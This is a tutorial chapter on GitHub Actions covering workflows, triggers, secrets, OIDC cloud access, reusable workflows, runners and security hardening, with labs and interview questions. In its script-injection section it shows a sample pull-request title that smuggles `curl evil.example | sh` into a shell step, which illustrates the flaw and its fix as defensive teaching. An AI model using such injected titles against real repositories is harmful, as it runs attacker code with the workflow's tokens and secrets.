# 12 · GitHub Actions and secure workflow engineering

[Index](../../README.md) · [← 11 CI/CD design](../11-ci-cd-design/README.md) · [13 GitLab CI and Jenkins →](../13-gitlab-jenkins/README.md)

> **In short:** GitHub Actions runs automation (tests, builds, deployments) directly from your GitHub repository in response to events. This chapter teaches workflows from the first file to production patterns: triggers, expressions, outputs, caching, matrices, environments and approvals, OIDC to clouds, reusable workflows, runners, and the security hardening every workflow needs.

**Before you start:** CI/CD principles (chapter 11) and Git with GitHub pull requests (chapter 04).  
**Related topics:** [04 Git](../04-git-collaboration/README.md) · [06 Builds and artifacts](../06-builds-artifacts-dependencies/README.md) · [11 CI/CD design](../11-ci-cd-design/README.md) · [13 GitLab CI and Jenkins](../13-gitlab-jenkins/README.md) · [22 IAM and secrets](../22-iam-secrets/README.md) · [23 Supply-chain security](../23-devsecops-supply-chain/README.md)

**Who needs this chapter:**

| Role | Priority | What to focus on |
|---|---|---|
| DevOps engineer | Core | Workflows, OIDC, and secure pipelines |
| SRE | Optional | Reading and fixing deployment workflows |
| Platform engineer | Core | Reusable workflows and organization-wide governance |

## Contents

- [1. What GitHub Actions is](#1-what-github-actions-is)
- [2. Core concepts](#2-core-concepts)
- [3. Your first workflow](#3-your-first-workflow)
- [4. Events and triggers](#4-events-and-triggers)
- [5. Expressions, contexts, and conditions](#5-expressions-contexts-and-conditions)
- [6. Passing data: outputs, artifacts, caches, and summaries](#6-passing-data-outputs-artifacts-caches-and-summaries)
- [7. Matrix builds](#7-matrix-builds)
- [8. Environments, approvals, and deployment protection](#8-environments-approvals-and-deployment-protection)
- [9. Secrets, variables, and the GITHUB_TOKEN](#9-secrets-variables-and-the-github_token)
- [10. OIDC: cloud access without stored keys](#10-oidc-cloud-access-without-stored-keys)
- [11. Reuse: reusable workflows, composite actions, and custom actions](#11-reuse-reusable-workflows-composite-actions-and-custom-actions)
- [12. Runners](#12-runners)
- [13. Concurrency, timeouts, and cancellation](#13-concurrency-timeouts-and-cancellation)
- [14. Security hardening (advanced)](#14-security-hardening-advanced)
- [15. Debugging workflows](#15-debugging-workflows)
- [16. Performance and cost](#16-performance-and-cost)
- [17. Governing Actions across an organization (for senior engineers)](#17-governing-actions-across-an-organization-for-senior-engineers)
- [18. Troubleshooting guide](#18-troubleshooting-guide)
- [19. Practice labs](#19-practice-labs)
- [20. Interview questions](#20-interview-questions)
- [21. Cheat sheet](#21-cheat-sheet)
- [References](#references)

---

**How to read this chapter.** Sections 1–9 take you from your first workflow to environments and secrets. Sections 10–13 cover cloud authentication, reuse, runners, and concurrency. Sections 14–16 are about security, debugging, and cost. Section 17 is for senior engineers governing Actions across an organization. Sections 18–21 are for practice.

## 1. What GitHub Actions is

GitHub Actions is GitHub's built-in automation system. You put **workflow** files (YAML) in `.github/workflows/`, and GitHub runs them on **runners** when something happens: a push, a pull request, a schedule, a manual click, a release.

It is used for CI (test every pull request), CD (deploy on merge), and repository automation (label issues, publish packages, update dependencies).

## 2. Core concepts

```mermaid
flowchart TB
  E[Event: push, pull_request, schedule...] --> W[Workflow file in .github/workflows]
  W --> J1[Job: test, on runner A]
  W --> J2[Job: build, on runner B]
  J1 --> S1[Step: checkout]
  J1 --> S2[Step: run tests]
  J2 --> S3[Step: uses an action]
  J1 -.needs.-> J3[Job: deploy, after test and build]
  J2 -.needs.-> J3
```

| Concept | Meaning |
|---|---|
| **Workflow** | A YAML file defining automation; a repository can have many |
| **Event** | What triggers a workflow (`on:`) |
| **Job** | A set of steps that runs on one runner; jobs run in parallel unless linked with `needs` |
| **Step** | A shell command (`run:`) or an action (`uses:`) |
| **Action** | A reusable step published in a repository (for example `actions/checkout`) |
| **Runner** | The machine that runs a job: GitHub-hosted VMs or your own (self-hosted) |
| **Context** | Data available in expressions: `github`, `env`, `secrets`, `matrix`, `needs`, `inputs`... |

Each job starts on a **fresh** machine (for GitHub-hosted runners). Nothing carries over between jobs unless you pass it explicitly as an output, artifact, or cache.

## 3. Your first workflow

A complete CI workflow for the sample service in this repository:

```yaml
# .github/workflows/ci.yml
name: ci

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read                       # least privilege for the automatic GITHUB_TOKEN

concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true             # a new push cancels the old run for the same branch

jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1   # v7.0.1, the pin used by this repository
        with:
          persist-credentials: false   # do not leave the token in .git/config
      - name: Show Python version
        run: python3 --version
      - name: Run service tests
        run: python3 -m unittest discover -s projects/01-local-service/app -v
```

Key habits already visible:
- **Explicit `permissions`** for the token.
- **Pinned actions** (by full commit SHA, section 14).
- **A specific runner image** (`ubuntu-24.04`) instead of the moving `ubuntu-latest` label when reproducibility matters.
- **A timeout** (the default is 360 minutes, far too long for a stuck job).
- **Concurrency** to cancel superseded pull-request runs.

This repository's own [validation workflow](../../.github/workflows/validate.yml) follows the same pattern.

## 4. Events and triggers

| Event | Runs when | Notes |
|---|---|---|
| `push` | Commits are pushed | Filter with `branches`, `tags`, `paths` |
| `pull_request` | A pull request is opened, updated, or reopened | Runs the merge of the PR into the base; **fork PRs get no secrets and a read-only token** |
| `pull_request_target` | Same events, but runs in the **base repository's context with secrets** | Dangerous with untrusted code (section 14) |
| `workflow_dispatch` | Someone clicks "Run workflow" or calls the API | Can define typed inputs |
| `schedule` | A cron schedule (UTC) | Runs on the default branch; may be delayed at busy times; in public repos, disabled after 60 days without repository activity |
| `release` | A release is published, created, and so on | Good for publishing packages |
| `workflow_call` | Another workflow calls this one | Makes a **reusable workflow** (section 11) |
| `workflow_run` | Another workflow finished | Runs with privileges; treat the other run's artifacts as untrusted |
| `merge_group` | A pull request enters a merge queue | Required for merge-queue checks |

```yaml
on:
  push:
    branches: [main, "release/**"]
    tags: ["v*"]
    paths-ignore: ["docs/**", "**.md"]
  pull_request:
    paths: ["services/api/**", ".github/workflows/api.yml"]
  workflow_dispatch:
    inputs:
      environment:
        type: choice
        options: [staging, production]
        required: true
  schedule:
    - cron: "17 3 * * 1"     # Mondays 03:17 UTC; odd minutes avoid the busy top of the hour
```

## 5. Expressions, contexts, and conditions

Expressions are written as `${{ ... }}` and evaluated by GitHub before the step runs.

| Context | Examples |
|---|---|
| `github` | `github.ref`, `github.sha`, `github.event_name`, `github.actor`, `github.repository` |
| `env` | Variables set with `env:` at workflow, job, or step level |
| `vars` | Configuration variables (non-secret) set in repository, environment, or organization settings |
| `secrets` | Encrypted secrets |
| `inputs` | Inputs of `workflow_dispatch` or `workflow_call` |
| `matrix` | The current matrix combination |
| `needs` | Results and outputs of jobs this job depends on |
| `steps` | Outputs and outcomes of earlier steps in the same job |
| `runner` | `runner.os`, `runner.arch`, `runner.temp` |

```yaml
jobs:
  deploy:
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    steps:
      - run: echo "Deploying ${{ github.sha }}"
      - name: Only when an earlier step failed
        if: failure()
        run: echo "Something failed"
      - name: Always clean up
        if: always()
        run: echo "cleanup"
```

Status functions: `success()` (the default), `failure()`, `always()`, `cancelled()`. Other useful functions: `contains()`, `startsWith()`, `format()`, `toJSON()`, `fromJSON()`, `hashFiles()`.

**Expressions are text substitution into your script.** `run: echo "${{ github.event.pull_request.title }}"` pastes an attacker-controlled title into a shell command. Pass untrusted values through environment variables instead (section 14).

## 6. Passing data: outputs, artifacts, caches, and summaries

### Step and job outputs

```yaml
jobs:
  build:
    runs-on: ubuntu-24.04
    outputs:
      version: ${{ steps.meta.outputs.version }}
    steps:
      - id: meta
        run: echo "version=1.4.${{ github.run_number }}" >> "$GITHUB_OUTPUT"
  deploy:
    needs: build
    runs-on: ubuntu-24.04
    steps:
      - run: echo "Deploying version ${{ needs.build.outputs.version }}"
```

Special files available to every step:

| File | Use |
|---|---|
| `$GITHUB_OUTPUT` | Set step outputs (`name=value`) |
| `$GITHUB_ENV` | Set environment variables for later steps |
| `$GITHUB_PATH` | Add a folder to `PATH` for later steps |
| `$GITHUB_STEP_SUMMARY` | Write Markdown shown on the run's summary page |

### Artifacts versus caches

| | Artifacts | Caches |
|---|---|---|
| Purpose | Keep *results*: test reports, built files, logs | *Speed up* future runs: dependencies, build caches |
| Lifetime | Retention period (configurable) | Evicted when unused or over the repository's size limit |
| Correctness | Must be exactly what was produced | Must never change the build result (chapter 06) |
| Actions | `actions/upload-artifact`, `actions/download-artifact` | `actions/cache`, or the built-in caching of `setup-*` actions |

```yaml
- uses: actions/cache@REPLACE_WITH_REVIEWED_SHA
  with:
    path: ~/.cache/pip
    key: pip-${{ runner.os }}-${{ hashFiles('**/requirements*.txt') }}
    restore-keys: |
      pip-${{ runner.os }}-
- uses: actions/upload-artifact@REPLACE_WITH_REVIEWED_SHA
  if: always()
  with:
    name: test-reports
    path: reports/*.xml
    retention-days: 14
```

(`REPLACE_WITH_REVIEWED_SHA` means: pin to the full commit SHA of a release you reviewed, section 14.)

Caches are scoped by branch: a run can use caches from its own branch and from the default branch (pull requests also from their base branch), which limits how an untrusted branch can affect others.

## 7. Matrix builds

Run the same job across combinations of versions or platforms:

```yaml
jobs:
  test:
    strategy:
      fail-fast: false            # let other combinations finish when one fails
      max-parallel: 4
      matrix:
        os: [ubuntu-24.04, windows-latest]
        python: ["3.11", "3.12", "3.13"]
        include:
          - os: ubuntu-24.04
            python: "3.12"
            coverage: true
        exclude:
          - os: windows-latest
            python: "3.11"
    runs-on: ${{ matrix.os }}
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
      - uses: actions/setup-python@REPLACE_WITH_REVIEWED_SHA
        with:
          python-version: ${{ matrix.python }}
      - run: python -m unittest discover -s tests -v
```

A matrix can generate at most 256 jobs per workflow run. Generate the matrix dynamically with a job that outputs JSON and `fromJSON()` when the list changes often.

## 8. Environments, approvals, and deployment protection

An **environment** (`staging`, `production`) groups deployment rules and secrets:

| Protection | Effect |
|---|---|
| Required reviewers | Named people or teams must approve before the job runs |
| Wait timer | A delay before the job starts |
| Deployment branches and tags | Only listed branches or tags may deploy here |
| Custom protection rules | An external check (a GitHub App) must approve, for example a change-management system |
| Environment secrets and variables | Available only to jobs targeting this environment, after protections pass |

```yaml
jobs:
  deploy-production:
    needs: deploy-staging
    runs-on: ubuntu-24.04
    environment:
      name: production
      url: https://shop.example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false          # queue deployments; never cancel one in progress
    steps:
      - run: ./scripts/deploy.sh production "${{ needs.build.outputs.digest }}"
```

Environments also show a deployment history per environment in the repository, and they affect the OIDC token's subject (section 10), which lets a cloud role trust only production-environment jobs.

## 9. Secrets, variables, and the GITHUB_TOKEN

| Kind | Scope | Use |
|---|---|---|
| Repository secrets | One repository | Credentials used by its workflows |
| Environment secrets | One environment in a repository | Production credentials, released only after approvals |
| Organization secrets | Selected repositories | Shared credentials (keep few) |
| Configuration variables (`vars`) | Same scopes | Non-secret settings such as region names |

```yaml
steps:
  - name: Call an API
    env:
      API_TOKEN: ${{ secrets.API_TOKEN }}
    run: curl --fail -H "Authorization: Bearer $API_TOKEN" https://api.example.com/v1/ping
```

**The `GITHUB_TOKEN`** is created automatically for each run and expires when the job ends. Set its permissions explicitly, read-only by default, and raise them only on jobs that need more:

```yaml
permissions:
  contents: read

jobs:
  release:
    permissions:
      contents: write        # create a release
      packages: write        # push to GitHub Container Registry
      id-token: write        # request an OIDC token
      attestations: write    # publish build provenance
```

**Fork pull requests** using the `pull_request` event receive no repository secrets and a read-only token, and maintainers can require approval before workflows run for first-time contributors.

**Masking is not protection.** GitHub hides exact secret values in logs, but encoded or transformed values, files, artifacts, and network requests can still leak them. Never print secrets, and never expose them to untrusted code.

## 10. OIDC: cloud access without stored keys

With `id-token: write`, a job can request a signed OIDC token from GitHub describing the repository, branch, environment, and workflow. Clouds exchange it for short-lived credentials if their **trust policy** matches. No long-lived cloud keys are stored in GitHub.

### AWS

```yaml
permissions:
  id-token: write
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: production
    steps:
      - uses: aws-actions/configure-aws-credentials@REPLACE_WITH_REVIEWED_SHA
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-deploy-production
          aws-region: eu-west-1
      - run: aws sts get-caller-identity
```

The IAM role's trust policy (illustrative account and names):

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": { "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com" },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:example-org/shop-api:environment:production"
        }
      }
    }
  ]
}
```

### Azure and Google Cloud

- **Azure:** add a federated credential to an app registration or user-assigned managed identity with the subject `repo:example-org/shop-api:environment:production`, then use the `azure/login` action with the client, tenant, and subscription IDs (no client secret).
- **Google Cloud:** create a Workload Identity Pool with a GitHub OIDC provider and an attribute condition such as `assertion.repository == 'example-org/shop-api'`, then use the `google-github-actions/auth` action with the provider and service account.

**Common subject formats:**

| Job context | `sub` claim |
|---|---|
| Job using an environment | `repo:ORG/REPO:environment:ENV_NAME` |
| Push to a branch (no environment) | `repo:ORG/REPO:ref:refs/heads/BRANCH` |
| Tag | `repo:ORG/REPO:ref:refs/tags/TAG` |
| Pull request | `repo:ORG/REPO:pull_request` |

**Trust narrowly.** A trust policy matching `repo:example-org/*` lets *every* repository in the organization, including pull requests, assume the role. Bind production roles to a specific repository and environment.

## 11. Reuse: reusable workflows, composite actions, and custom actions

| Mechanism | What it is | Good for | Called with |
|---|---|---|---|
| **Reusable workflow** | A whole workflow with `on: workflow_call`, its own jobs and runners | A standard build, test, or deploy pipeline shared by many repositories | `jobs.<id>.uses: org/repo/.github/workflows/x.yml@SHA` |
| **Composite action** | Several steps packaged as one action (`runs: using: composite`) | Shared setup steps inside a job | `steps[*].uses: org/actions/setup-tools@SHA` |
| **JavaScript or Docker action** | Code that runs as a step | Logic that needs a real programming language | `steps[*].uses: ...` |

**A reusable deploy workflow:**

```yaml
# example-org/platform-workflows/.github/workflows/deploy.yml
on:
  workflow_call:
    inputs:
      environment:
        type: string
        required: true
      image-digest:
        type: string
        required: true
    outputs:
      deployed-url:
        value: ${{ jobs.deploy.outputs.url }}
jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: ${{ inputs.environment }}
    outputs:
      url: ${{ steps.out.outputs.url }}
    steps:
      - run: echo "deploying ${{ inputs.image-digest }} to ${{ inputs.environment }}"
      - id: out
        run: echo "url=https://${{ inputs.environment }}.example.com" >> "$GITHUB_OUTPUT"
```

The caller:

```yaml
jobs:
  deploy-staging:
    uses: example-org/platform-workflows/.github/workflows/deploy.yml@REPLACE_WITH_REVIEWED_SHA
    with:
      environment: staging
      image-digest: ${{ needs.build.outputs.digest }}
    secrets: inherit
```

**A composite action:**

```yaml
# action.yml
name: setup-tools
description: Install the standard toolchain
runs:
  using: composite
  steps:
    - shell: bash
      run: |
        echo "installing pinned tool versions"
        ./scripts/install-tools.sh
```

Version shared workflows and actions with tags, and have consumers pin to a commit SHA, so a change in the shared repository cannot silently change (or compromise) every caller.

## 12. Runners

| Runner type | Good for | Watch out for |
|---|---|---|
| GitHub-hosted standard (`ubuntu-24.04`, `windows-latest`, `macos-latest`) | Most CI; fresh VM per job, no maintenance | Fixed sizes; images change over time |
| GitHub-hosted larger runners (more CPU, GPU, ARM) | Heavy builds, tests, ARM targets | Cost; availability by plan |
| Self-hosted runners | Private network access, special hardware, cost control at scale | **You** patch, isolate, and clean them; risky with untrusted code |
| Ephemeral self-hosted runners on Kubernetes (Actions Runner Controller) | Autoscaled, one job per runner pod | You operate the controller and node pools |

```yaml
runs-on: [self-hosted, linux, x64, build-pool]   # labels select a self-hosted runner group
```

**Self-hosted runner safety:**
- Never attach self-hosted runners to **public** repositories: anyone can open a pull request that runs code on your machine.
- Use **ephemeral** runners (a new runner per job) so nothing persists between jobs: no leftover credentials, caches, or malware.
- Separate runner groups by trust level, and keep runners for untrusted work away from internal networks and production credentials.

## 13. Concurrency, timeouts, and cancellation

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.head_ref || github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}   # cancel old PR runs, never main or deploys
```

- **Validation runs:** cancel superseded runs to save time and runners.
- **Deployments:** one per environment, queued, never cancelled mid-way (section 8).
- **Always set `timeout-minutes`** on jobs (and long steps), so stuck jobs fail fast instead of holding runners for six hours.

## 14. Security hardening (advanced)

### 1. Least-privilege token

Set `permissions: contents: read` at the workflow level and raise permissions per job. Also set the repository or organization default token permission to read-only.

### 2. Pin dependencies

Tags such as `@v4` can be moved to different code at any time. In March 2025, the popular `tj-actions/changed-files` action was compromised and its version tags were repointed to malicious code that exposed secrets in logs of many repositories that referenced it by tag. Defenses:

- **Pin third-party actions to full-length commit SHAs**, with a comment noting the version, and update them through Dependabot or Renovate (both understand SHA pins).
- **Or use a workflow dependency lockfile.** GitHub documents a lockfile at `.github/workflows/actions.lock`, generated and updated by the `gh actions-lock` GitHub CLI extension, which pins every action, including actions used by your actions. It does not pin reusable workflow calls, which you still pin by commit SHA. Do not edit the lockfile by hand.
- **Restrict which actions may run** with organization policy (GitHub-owned, verified creators, or an allowlist), and require SHA pinning where the policy is available.
- **Review an action before adopting it:** maintainer, activity, permissions it needs, and what it does with your token.

### 3. Prevent script injection

Never put untrusted text (issue titles, pull request titles and bodies, branch names, commit messages) directly into `run:` scripts with `${{ }}`:

```yaml
# Vulnerable: a PR titled  x"; curl evil.example | sh; echo "  runs the attacker's command
- run: echo "Title: ${{ github.event.pull_request.title }}"

# Safe: the value arrives as data in an environment variable
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $PR_TITLE"
```

### 4. Be careful with privileged triggers

- **`pull_request_target`** runs with the base repository's secrets and a write-capable token. **Never check out and run the pull request's code** in such a workflow. Use it only for safe metadata tasks such as labeling.
- **`workflow_run`** also runs with privileges. If it downloads artifacts produced by an untrusted pull-request run, treat their contents as attacker-controlled (artifact poisoning): do not execute them, and validate before use.

### 5. Protect the workflows themselves

Add `.github/workflows/` to CODEOWNERS with the platform or security team, protect release branches and tags, and require review for changes. Whoever can change a workflow can usually use its secrets.

### 6. Produce and verify provenance

```yaml
permissions:
  id-token: write
  attestations: write
  contents: read
steps:
  - uses: actions/attest-build-provenance@REPLACE_WITH_REVIEWED_SHA
    with:
      subject-name: ghcr.io/example-org/shop-api
      subject-digest: ${{ steps.build.outputs.digest }}
      push-to-registry: true
```

```bash
gh attestation verify oci://ghcr.io/example-org/shop-api@sha256:REPLACE --owner example-org
```

Combine with dependency review on pull requests, code scanning, and secret scanning with push protection (chapter 23).

### Hardening checklist

| Control | Done when |
|---|---|
| Token permissions | Workflow default `contents: read`; per-job increases only |
| Action pinning | Full SHAs or the lockfile; updates via automated PRs |
| Allowed actions policy | Restricted at organization level |
| Untrusted input | Never interpolated into `run:` |
| Privileged triggers | No checkout of PR head code in `pull_request_target` |
| Secrets | Environment-scoped, released after approvals; OIDC instead of cloud keys |
| Runners | Ephemeral; no self-hosted runners on public repositories |
| Workflow files | CODEOWNERS review |
| Provenance | Attestations generated for release artifacts and verified at deploy |

## 15. Debugging workflows

| Problem | Try |
|---|---|
| Need more detail | Re-run the job with "Enable debug logging", or set the secret or variable `ACTIONS_STEP_DEBUG` to `true` (runner diagnostics: `ACTIONS_RUNNER_DEBUG`) |
| Inspect the event payload | `run: cat "$GITHUB_EVENT_PATH"` (it can contain user-supplied text; treat as data) |
| See all contexts | `run: echo '${{ toJSON(github) }}'` in a test repository (avoid in sensitive repos) |
| Run locally | Tools such as `act` approximate GitHub's runners in Docker; useful for quick checks, not identical |
| A job was skipped | Check the event type, branch and path filters, `if:` conditions, and whether a `needs` job failed |
| Summaries for humans | Write Markdown to `$GITHUB_STEP_SUMMARY` (test counts, deployed versions, links) |

## 16. Performance and cost

- Cache dependencies (section 6) and use registry-backed Docker layer caches (chapter 07).
- Split slow test suites into parallel matrix shards.
- Use path filters so unrelated changes do not run every workflow (with an always-run gate for required checks, chapter 11).
- Cancel superseded pull-request runs.
- Use larger or ARM runners where they shorten the critical path enough to pay for themselves.
- Windows and macOS minutes cost more than Linux minutes on GitHub-hosted runners; check current pricing and run those platforms only where needed.
- Set artifact retention to what you actually need.

## 17. Governing Actions across an organization (for senior engineers)

| Area | Recommendation |
|---|---|
| Allowed actions | Allowlist GitHub-owned and reviewed third-party actions; require SHA pinning where policy allows |
| Default token permissions | Read-only at organization level |
| Required checks | Repository rulesets requiring the standard CI checks on default branches |
| Shared pipelines | A central repository of versioned reusable workflows and composite actions owned by the platform team |
| Runners | Runner groups by trust level, restricted to specific repositories; ephemeral, autoscaled self-hosted runners where needed |
| Cloud access | One OIDC role per repository and environment, created from code (chapter 16), never organization-wide wildcards |
| Secrets | Prefer environment secrets and OIDC; audit organization secrets regularly |
| Audit | Stream the organization audit log to your security tooling (chapter 57) |
| Migration | Moving from Jenkins or GitLab: start with reusable workflows for the common stacks, migrate repository by repository (chapter 13) |

## 18. Troubleshooting guide

| Symptom | Likely cause | Fix |
|---|---|---|
| Workflow does not start | Wrong event, branch or path filters, the file is not on the right branch, `[skip ci]` in the commit message | Check `on:`; the Actions tab shows only workflows present on the triggering ref |
| Scheduled workflow never runs | Not on the default branch, disabled after inactivity in a public repo, or delayed | Check the default branch; re-enable the workflow |
| `Resource not accessible by integration` | The `GITHUB_TOKEN` lacks a permission | Add the specific `permissions:` entry to the job |
| `Not authorized to perform sts:AssumeRoleWithWebIdentity` | Trust policy subject or audience does not match the token | Compare the job's environment, branch, and repository with the policy's `sub` and `aud` |
| Secret is empty | Fork pull request, wrong environment, or wrong secret name | Secrets are withheld from forks by design; check environment scoping |
| Cache never restores | Key changes every run, or branch scoping | Check `hashFiles` inputs; add `restore-keys` |
| Job waits for a runner forever | No runner matches the labels, or runner capacity is exhausted | Check `runs-on` labels and the runner group's repository access |
| Matrix job cancelled for no reason | `fail-fast` stopped it after another combination failed | `fail-fast: false` when you need all results |
| Required check blocks a PR that did not touch its files | Path filters skipped the workflow | Always-run gate job (chapter 11) |
| A deploy was cancelled half-way | `cancel-in-progress: true` on a deployment group | Use `false` for deployments |
| Action broke after an update | A moving tag pointed to new code | Pin to a SHA; update deliberately |

## 19. Practice labs

### Lab 1: first workflow (basic)

Create `.github/workflows/ci.yml` from section 3 in a fork or copy of this repository. Push a pull request, watch it run, then break a test and watch the check fail. Add a job summary showing the number of tests run.

### Lab 2: outputs, artifacts, and needs (intermediate)

Add a `build` job that writes a version to `$GITHUB_OUTPUT` and uploads a file as an artifact, and a `deploy` job (`needs: build`) that reads both. Confirm the artifact appears on the run page.

### Lab 3: matrix (intermediate)

Run the sample tests across three Python versions with `actions/setup-python`. Make one version fail on purpose and compare `fail-fast: true` with `fail-fast: false`.

### Lab 4: an approval gate (intermediate)

Create `staging` and `production` environments. Require a reviewer for production and restrict it to the `main` branch. Build a workflow that deploys (simulated with `echo`) to staging automatically and to production after approval. Try to deploy production from another branch and observe the rule block it.

### Lab 5: see script injection, then fix it (advanced)

In a **private test repository**, create a workflow on `pull_request` that runs `echo "${{ github.event.pull_request.title }}"`. Open a pull request titled `hello"; echo INJECTED; echo "`. Observe the injected command in the log. Fix it with an environment variable and confirm the title is printed literally.

### Lab 6: OIDC to a cloud sandbox (advanced, needs a cloud account)

Create an OIDC trust in a sandbox account restricted to your test repository and an `oidc-test` environment, and run `aws sts get-caller-identity` (or the Azure or Google equivalent) from a workflow without any stored keys. Then change the environment name in the workflow and confirm the credential exchange is denied.

### Lab 7: a reusable workflow (advanced)

Move the test job into a reusable workflow in a separate repository, call it from two repositories pinned to a commit SHA, then change the reusable workflow and observe that callers do not change until you update the pin.

## 20. Interview questions

<details><summary><b>1. (Basic) What are workflows, jobs, steps, and runners?</b></summary>

A workflow is a YAML file triggered by events. It contains jobs, each running on a runner (a GitHub-hosted VM or self-hosted machine), in parallel unless linked with `needs`. Each job has steps: shell commands or actions. Jobs are isolated; data moves between them through outputs, artifacts, or caches.

</details>

<details><summary><b>2. (Basic) What is the difference between artifacts and caches?</b></summary>

Artifacts preserve the results of a run (reports, built files) for later jobs or people, with a retention period. Caches speed up future runs by restoring reusable files like dependencies and may be evicted at any time. A build must be correct with no cache; artifacts must be exactly what was produced.

</details>

<details><summary><b>3. (Basic) Why set <code>permissions</code> in a workflow?</b></summary>

To limit what the automatic `GITHUB_TOKEN` can do. With `contents: read` by default and specific increases per job, a compromised step or action can do far less damage, such as not being able to push code or create releases.

</details>

<details><summary><b>4. (Intermediate) How do you deploy to AWS from Actions without storing access keys?</b></summary>

Grant `id-token: write`, use the AWS credentials action to exchange GitHub's OIDC token for a role, and configure the role's trust policy to accept only the expected audience and subject, for example `repo:org/repo:environment:production`. Credentials last minutes and nothing secret is stored in GitHub.

</details>

<details><summary><b>5. (Intermediate) Reusable workflow or composite action?</b></summary>

A reusable workflow is a whole workflow with its own jobs, runners, environments, and secrets, ideal for standard pipelines shared across repositories. A composite action bundles steps that run inside the caller's job, ideal for shared setup logic. Pin either to a commit SHA in consumers.

</details>

<details><summary><b>6. (Intermediate) How do you require approval before production deploys?</b></summary>

Create a `production` environment with required reviewers and deployment-branch restrictions, put production secrets in that environment, and have the deploy job reference it. The job pauses until approved, and its secrets are released only after approval. Add concurrency so deployments queue.

</details>

<details><summary><b>7. (Intermediate) Why can't a pull request from a fork access secrets, and how do you test it?</b></summary>

So untrusted contributors cannot steal them: with `pull_request`, forks get a read-only token and no secrets. Run tests that need no secrets on the pull request, and run privileged steps (integration tests against real services, publishing) after a maintainer merges, or after review using a separate, carefully designed workflow.

</details>

<details><summary><b>8. (Advanced) What is script injection in GitHub Actions?</b></summary>

Using `${{ }}` to insert attacker-controlled text (PR titles, branch names, issue bodies) directly into a `run:` script, so the text becomes shell code. Fix it by passing such values through environment variables and quoting them, and by validating inputs.

</details>

<details><summary><b>9. (Advanced) Why is <code>pull_request_target</code> dangerous?</b></summary>

It runs in the base repository's context with secrets and a write-capable token, even for pull requests from forks. If the workflow checks out and runs the pull request's code (build scripts, tests, dependencies), the attacker's code runs with those privileges. Use it only for tasks that never execute the PR's code.

</details>

<details><summary><b>10. (Advanced) Why pin actions to commit SHAs?</b></summary>

Tags are mutable; a compromised maintainer account can repoint `v4` to malicious code, which then runs in every workflow using the tag with access to its secrets, as happened with a widely used action in 2025. SHA pins (or the workflow dependency lockfile) make the code immutable; Dependabot or Renovate keep pins updated.

</details>

<details><summary><b>11. (Advanced) What are the risks of self-hosted runners?</b></summary>

They may persist state between jobs (credentials, caches, malware), sit inside your network, and run whatever code a workflow executes. On public repositories anyone can trigger them through pull requests. Use ephemeral runners, isolate runner groups by trust level, restrict them to specific repositories, and keep them away from production credentials.

</details>

<details><summary><b>12. (Senior) How would you govern GitHub Actions for a 500-repository organization?</b></summary>

Read-only default token permissions; an allowed-actions policy with SHA pinning; rulesets requiring standard checks; a central repository of versioned reusable workflows; OIDC roles per repository and environment managed as code; ephemeral, autoscaled runner groups by trust level; environment-scoped secrets with approvals for production; CODEOWNERS on workflow files; build provenance for releases; and audit-log streaming to security monitoring.

</details>

## 21. Cheat sheet

| Need | Syntax |
|---|---|
| Least-privilege token | `permissions: { contents: read }` |
| Cancel old runs on a branch | `concurrency: { group: ..., cancel-in-progress: true }` |
| Job dependency | `needs: [build, test]` |
| Condition | `if: github.ref == 'refs/heads/main'` |
| Run even after failure | `if: always()` / only on failure: `if: failure()` |
| Set a step output | `echo "key=value" >> "$GITHUB_OUTPUT"` |
| Read a job output | `${{ needs.build.outputs.key }}` |
| Set env for later steps | `echo "KEY=value" >> "$GITHUB_ENV"` |
| Job summary | `echo "### Done" >> "$GITHUB_STEP_SUMMARY"` |
| Matrix | `strategy: { matrix: { python: ["3.12", "3.13"] } }` |
| Environment with approval | `environment: production` |
| OIDC | `permissions: { id-token: write }` |
| Reusable workflow | `on: workflow_call` / caller: `jobs.x.uses: org/repo/.github/workflows/f.yml@SHA` |
| Timeout | `timeout-minutes: 15` |
| Safe untrusted input | `env: { TITLE: ${{ github.event.pull_request.title }} }` then `"$TITLE"` |
| Debug logging | Secret or variable `ACTIONS_STEP_DEBUG=true` |
| Verify provenance | `gh attestation verify oci://IMAGE@DIGEST --owner ORG` |

## References

- [Workflow syntax](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax)
- [Events that trigger workflows](https://docs.github.com/en/actions/using-workflows/events-that-trigger-workflows)
- [Contexts reference](https://docs.github.com/en/actions/learn-github-actions/contexts)
- [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [Workflow dependency lockfiles](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles)
- [OpenID Connect in GitHub Actions](https://docs.github.com/en/actions/concepts/security/openid-connect)
- [Reusing workflows](https://docs.github.com/en/actions/using-workflows/reusing-workflows)
- [Managing environments for deployment](https://docs.github.com/en/actions/deployment/targeting-different-environments/using-environments-for-deployment)
- [Artifact attestations](https://docs.github.com/en/actions/security-for-github-actions/using-artifact-attestations/using-artifact-attestations-to-establish-provenance-for-builds)
- [Actions Runner Controller](https://docs.github.com/en/actions/hosting-your-own-runners/managing-self-hosted-runners-with-actions-runner-controller/about-actions-runner-controller)
- [Dependabot version updates for actions](https://docs.github.com/en/code-security/dependabot/working-with-dependabot/keeping-your-actions-up-to-date-with-dependabot)

---

